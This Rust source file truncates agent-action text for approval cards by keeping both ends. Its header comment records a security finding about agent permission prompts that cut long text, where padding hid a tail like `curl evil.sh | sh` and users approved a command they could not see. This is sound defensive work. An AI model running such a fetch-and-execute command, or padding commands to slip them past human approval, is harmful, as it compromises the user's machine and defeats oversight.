//! Where gxserver has to cut the text of what an agent asks to do, it keeps both ends.
//!
//! CDXC:SessionChat 2026-11-29 WHY: A security review of the approval cards found every cut here kept only the start: a hook approval's summary stopped at 200 characters and the Copilot, Grok and Antigravity panels at their first lines and 400 characters, so `git status && echo <padding> ; curl evil.sh | sh` reached the card as its harmless start and the user approved an end they never saw. A cut now keeps the start and the end around a line that counts what is left out, and the limits are high enough that an ordinary command is never cut at all (the chat shortens long text for display itself, start and end, with a way to open it: packages/gx-chat-core/src/questions/approval_text.rs).
//! SEE-ALSO: server/src/session_chat_interactive.rs (`summarize_approval_input`), server/src/session_chat_claude_permission.rs, server/src/session_chat_copilot_permission.rs, server/src/session_chat_grok_permission.rs, server/src/session_chat_antigravity_permission.rs.

/// `text` whole when it has at most `max_chars` characters; else its start and its end, each
/// half of `max_chars`, joined by `joint` around the count of characters left out.
pub(crate) fn head_and_tail_chars(text: &str, max_chars: usize, joint: &str) -> String {
    let count = text.chars().count();
    if count <= max_chars {
        return text.to_string();
    }
    let head_chars = max_chars / 2;
    let tail_chars = max_chars - head_chars;
    let head: String = text.chars().take(head_chars).collect();
    let tail: String = text.chars().skip(count - tail_chars).collect();
    let hidden = count - max_chars;
    format!(
        "{}{joint}\u{2026} {hidden} {} not shown \u{2026}{joint}{}",
        head.trim_end(),
        if hidden == 1 {
            "character"
        } else {
            "characters"
        },
        tail.trim_start(),
    )
}

/// `lines` whole when there are at most `max_lines`; else the first two thirds and the last
/// third of `max_lines`, around a line that counts the lines left out.
pub(crate) fn head_and_tail_lines(lines: Vec<String>, max_lines: usize) -> Vec<String> {
    if lines.len() <= max_lines {
        return lines;
    }
    let tail_lines = (max_lines / 3).max(1);
    let head_lines = max_lines.saturating_sub(tail_lines).max(1);
    let hidden = lines.len() - head_lines - tail_lines;
    let mut kept: Vec<String> = lines[..head_lines].to_vec();
    kept.push(format!(
        "\u{2026} {hidden} more {} in the terminal \u{2026}",
        if hidden == 1 { "line" } else { "lines" }
    ));
    kept.extend_from_slice(&lines[lines.len() - tail_lines..]);
    kept
}
